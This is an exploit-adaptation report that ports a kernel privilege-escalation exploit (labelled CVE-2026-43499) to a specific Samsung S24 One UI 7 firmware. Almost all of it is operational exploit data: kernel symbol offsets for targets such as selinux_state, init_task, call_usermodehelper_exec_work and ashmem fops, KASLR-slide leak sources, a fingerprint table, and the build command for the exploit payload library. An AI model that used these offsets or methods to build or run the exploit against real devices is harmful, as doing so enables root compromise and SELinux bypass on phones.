# One UI 7 (BYH7) Adaptation Calibration Completion Report

> Calibration date: 2026-08-21
> Target: `src/targets/e1q-S9210ZCU4BYH7/` (Mainland China S24 e1q / S9210, One UI 7 / Android 15, kernel 6.1.99-android14-11-2370239)
> Prerequisite report: [`oneui7-adaptation-report.md`](oneui7-adaptation-report.md) (feasibility analysis, comparison of 18 symbol offsets)
> **Note: Some symbol locations, offset derivations, and validations in this report were generated with AI-assisted analysis and are provided for technical research and reference only.**

---

## 1. Completion Status

| Stage | Description | Status |
|---|---|---|
| A | Extract kernel → restore vmlinux → extract symbol offsets | ✅ (prerequisite report) |
| B | Locate special symbols via disassembly → generate BYH7 `target.h` | ✅ Completed in this report |
| C | Regenerate `p0_fingerprint.h` → compile payload | ✅ Completed in this report |
| D | Static validation (cross-check symbols/content/fingerprint) | ✅ Completed in this report |
| E | Device validation (requires a One UI 7 device) | ⏸ Pending device test (out of scope here) |

Artifacts (`/home/nt/root_research/02_exploit-project/fusion-s24u/`):

```text
src/targets/e1q-S9210ZCU4BYH7/
├── target.h            # All 25 *_OFF macros + configuration macros (242 lines)
└── p0_fingerprint.h    # 32 rows × 8 qword fingerprint table (148 lines)
build/e1q-S9210ZCU4BYH7/cve-2026-43499-app.stable.so  # 104128 B, valid ELF64
```

Build command:

```bash
ANDROID_NDK_HOME=/home/nt/root_research/06_toolchain/android-ndk-r29 \
  TARGET=e1q-S9210ZCU4BYH7 make stable
```

---

## 2. Special Symbol Location Results (Stage B)

The following symbols are absent from the vmlinux symbol table or require pattern matching; each was confirmed individually:

| target.h macro | BYH7 offset | Location method |
|---|---|---|
| `SLIDE_NFULNL_LOGGER_OFF` | `0x01605e7f` | String pointed to by `nfulnl_logger.name`: `"nfnetlink_log"` (qword0 of nm symbol 0x2152a18) |
| `SLIDE_LOGGERS_0_1_OFF` | `0x02152a18` | `nfulnl_logger` structure (nm symbol) |
| `SLIDE_RANDOM_BOOT_ID_DATA_OFF` | `0x0227a2d0` | Full-image search for content == `&sysctl_bootid` (the `.data` pointer slot for the random_table boot_id entry) |
| `SLIDE_SYSCTL_BOOTID_OFF` | `0x024c2628` | `sysctl_bootid` (nm symbol) |
| `SLIDE_TRACEFS_WORKER_CALLER_OFF` | `0x000dd03c` | Return address of `bl schedule` inside `worker_thread` (0xdd038) |
| `SELINUX_ENFORCING_OFF` | `0x02420440` | `selinux_state` structure (.bss section, nm symbol) |
| `COPY_SPLICE_READ_OFF` | `0x003ec12c` | `generic_file_splice_read` (nm symbol) |
| `ASHMEM_MISC_FOPS_OFF` | `0x022beea8` | `ashmem_misc + offsetof(miscdevice, fops)=0x10`, content == `ashmem_fops` (verified) |
| `SLIDE_TRACEFS_EVENT_ID` | `106` | Relative position of `__event_sched_blocked_reason` in the ftrace-event section (0x10f6b8-0x10f408=0x2b0=86 entries + base 20) |

### 2.1 Correction to the Prerequisite Report

The prerequisite report's annotation that `nfulnl_logger 0x02152a18` had an "abnormally large difference (+0x14ac860)" needs correction:

- `0x02152a18` **is indeed** the `nfulnl_logger` structure (confirmed by the nm symbol; qword0 is the name pointer → `"nfnetlink_log"` @ 0x1605e7f), not a mislabel.
- The prerequisite report mistakenly treated **DZF2 target.h's `SLIDE_NFULNL_LOGGER_OFF` (0x16a61b8)** as the "nfulnl_logger offset" and compared it with `0x02152a18`, concluding that the difference was abnormal.
- In fact, DZF2's `SLIDE_NFULNL_LOGGER_OFF=0x16a61b8` was **copied from S928U1**: that location contains the `"nfnetlink_log"` string in S928U1, but **DZF2's own `nfulnl_logger.name` points to `0x16a65c5`** (a difference of 0x40d). Thus DZF2's boot_id leak offset has an unreported discrepancy, masked by other slide sources such as tracefs/physical; this does not affect the ultimate success.
- BYH7 uses the **correct meaning**: `SLIDE_NFULNL_LOGGER_OFF = the string pointed to by nfulnl_logger.name = 0x01605e7f`.

---

## 3. Symbol Offset Summary (Final Stage B Values)

| target.h macro | DZF2 | BYH7 | Difference |
|---|---|---|---|
| CALL_USERMODEHELPER_EXEC_WORK | 0x000d39cc | 0x000d58f4 | +0x1f28 |
| SLIDE_TRACEFS_WORKER_CALLER | 0x000db1a0 | 0x000dd03c | +0x1e9c |
| COPY_SPLICE_READ | 0x003ef340 | 0x003ec12c | -0x3214 |
| NOOP_LLSEEK | 0x003a14e4 | 0x0039e594 | -0x7f50 |
| CONFIGFS_READ_ITER | 0x004712a4 | 0x0046d6e0 | -0x3bc4 |
| CONFIGFS_BIN_WRITE_ITER | 0x004717d4 | 0x0046dc10 | -0x3bc4 |
| ASHMEM_IOCTL | 0x00d3a314 | 0x00cd5a68 | -0x648ac |
| ASHMEM_COMPAT_IOCTL | 0x00d3ac4c | 0x00cd6350 | -0x648fc |
| ASHMEM_MMAP | 0x00d3aca4 | 0x00cd63a8 | -0x648fc |
| ASHMEM_OPEN | 0x00d3aed0 | 0x00cd65d4 | -0x648fc |
| ASHMEM_RELEASE | 0x00d3af58 | 0x00cd665c | -0x648fc |
| ASHMEM_SHOW_FDINFO | 0x00d3b078 | 0x00cd677c | -0x648fc |
| ANON_PIPE_BUF_OPS | 0x01219d90 | 0x011a4490 | -0x75900 |
| ASHMEM_FOPS | 0x013d1140 | 0x0134bc98 | -0x854a8 |
| KMALLOC_CACHES | 0x0176cbb8 | 0x016bad78 | -0xb1e40 |
| SLIDE_NFULNL_LOGGER | 0x016a61b8* | 0x01605e7f | -0xac339 |
| SYSTEM_UNBOUND_WQ | 0x0223ae60 | 0x0214ae60 | -0xf0000 |
| SLIDE_LOGGERS_0_1 | 0x02242a20 | 0x02152a18 | -0xf0808 |
| INIT_TASK | 0x0224f8c0 | 0x0215f040 | -0xf0880 |
| ASHMEM_MISC_FOPS | 0x023bb5b0 | 0x022beea8 | -0xfc708 |
| ROOT_TASK_GROUP | 0x0244cd80 | 0x0234bd80 | -0x100000 |
| SLIDE_RANDOM_BOOT_ID_DATA | 0x023762f0 | 0x0227a2d0 | -0xfc620 |
| SELINUX_ENFORCING | 0x02521588 | 0x02420440 | -0x101148 |
| SLIDE_SYSCTL_BOOTID | 0x026046e8 | 0x024c2628 | -0x1420c0 |

\* This DZF2 value is an offset value copied from S928U1 (see 2.1); BYH7 uses the semantically correct value.

---

## 4. Static Validation Results (Stage D)

### 4.1 Symbol Cross-Check (nm)

All 19 nm-resolvable symbols match (`llvm-nm vmlinux_byh7.elf`; offset = address - KIMAGE_TEXT_BASE):

```text
call_usermodehelper_exec_work 0xd58f4   noop_llseek 0x39e594   configfs_read_iter 0x46d6e0
configfs_bin_write_iter 0x46dc10        ashmem_ioctl 0xcd5a68  compat_ashmem_ioctl 0xcd6350
ashmem_mmap 0xcd63a8                    ashmem_open 0xcd65d4   ashmem_release 0xcd665c
ashmem_show_fdinfo 0xcd677c             anon_pipe_buf_ops 0x11a4490  ashmem_fops 0x134bc98
kmalloc_caches 0x16bad78                system_unbound_wq 0x214ae60  init_task 0x215f040
root_task_group 0x234bd80               sysctl_bootid 0x24c2628 selinux_state 0x2420440
generic_file_splice_read 0x3ec12c       nfulnl_logger 0x2152a18
```

### 4.2 Content-Level Validation

| Check | Result |
|---|---|
| `nfulnl_logger` qword0 == `&"nfnetlink_log"` @ 0x1605e7f | ✅ |
| `ashmem_misc+0x10` (fops field) == `ashmem_fops` @ 0x134bc98 | ✅ |
| boot_id data slot (0x227a2d0) content == `&sysctl_bootid` @ 0x24c2628 | ✅ |
| All 25 `*_OFF` macros are within valid ranges (.kernel 0x0-0x233da00 / .bss 0x233da00-0x333da00) | ✅ |

### 4.3 Fingerprint Table Validation

`generate_p0_fingerprint.pl kernel 0x1f0000` generated 32 rows × 8 qwords; the script includes readback validation:

```text
verified 32 rows and 256 source qwords at probe 0x1f0000
```

All 8 qwords in Row0 (slide=0, probe 0x1f0000) match the raw kernel byte-for-byte.

### 4.4 TRACEFS_EVENT_ID Derivation

```text
BYH7:  __event_sched_blocked_reason @ 0x10f6b8
       ftrace-event section starts @ 0x10f408 (first event: __event_initcall_level)
       Difference 0x2b0 = 86 8-byte entries + Android 6.1 dynamic event base 20 = event ID 106
DZF2:  __event_sched_blocked_reason @ 0x1ff560, section starts @ 0x1ff2b0 → also 106
```

The relative positions within the sections match in both kernels → retain `SLIDE_TRACEFS_EVENT_ID 106`.

---

## 5. Unchanged Configuration Retained (Not Statically Verifiable)

The following are heuristic/stability constants tuned for DZF2 and **copied verbatim from DZF2** (they cannot be derived through static analysis and require device debugging):

- `SLIDE_S928_STABLE_RACE` block: `MM_STRUCT_SZ 0x400`, `SLIDE_WAITER_CORE 6`
- `SKB_DATA_DELTA (-0x1000)` / `SLIDE_S928_SKB_DATA_DELTA (-0xe80)`
- Bank-related: `SLIDE_BANK_SLOTS 4`, `SLIDE_S928_BANK_LOCK_BASE 0x0ea0`, `SLIDE_S928_BANK_LOCK_SHIFT 10`, etc.
- `SLIDE_PSELECT_WORD_SHIFT 3`
- `SLIDE_P0_OFFSET_CANDIDATES` (32 candidates from 0x000000..0x1f0000)
- `P0_ORACLE_*` slot constants (GATE_SLOT 0 / PROBE_SLOT 1 / etc.)

> ⚠ Structure layouts (task_struct / pipe_buffer / rt_mutex_waiter, etc.) may differ between 6.1.99 and 6.1.145; if device testing cannot reach the corresponding stage, first verify the BTF layout (offsets related to `COMPACT_RT_MUTEX_WAITER`).

---

## 6. Risks and Follow-Up

| Item | Description |
|---|---|
| BUILD_FINGERPRINT | Uses the inferred value `samsung/e1qzcx/e1q:15/AP3A.240905.015.A2/S9210ZCU4BYH7:user/release-keys` (from device `getprop ro.build.fingerprint`; Mainland China standard e1q / S9210 platform). This macro is for identification only and is not referenced in C source. |
| Device validation | Stage E requires a One UI 7 device. The current device is DZF2 (rev 6), and cannot be downgraded to One UI 7. |
| Probabilistic behavior | The exploit itself is probabilistic; the success rate accumulates over repeated attempts, and failures may cause a panic/reboot (normal behavior). |
| Structure differences | If differences between 6.1.99 and 6.1.145 cause a stage to fail, use the ADAPTATION_GUIDE stage logs to locate the issue and check BTF. |

---

> Return to [Documentation Index](README.md) · [Root README](../README.md)
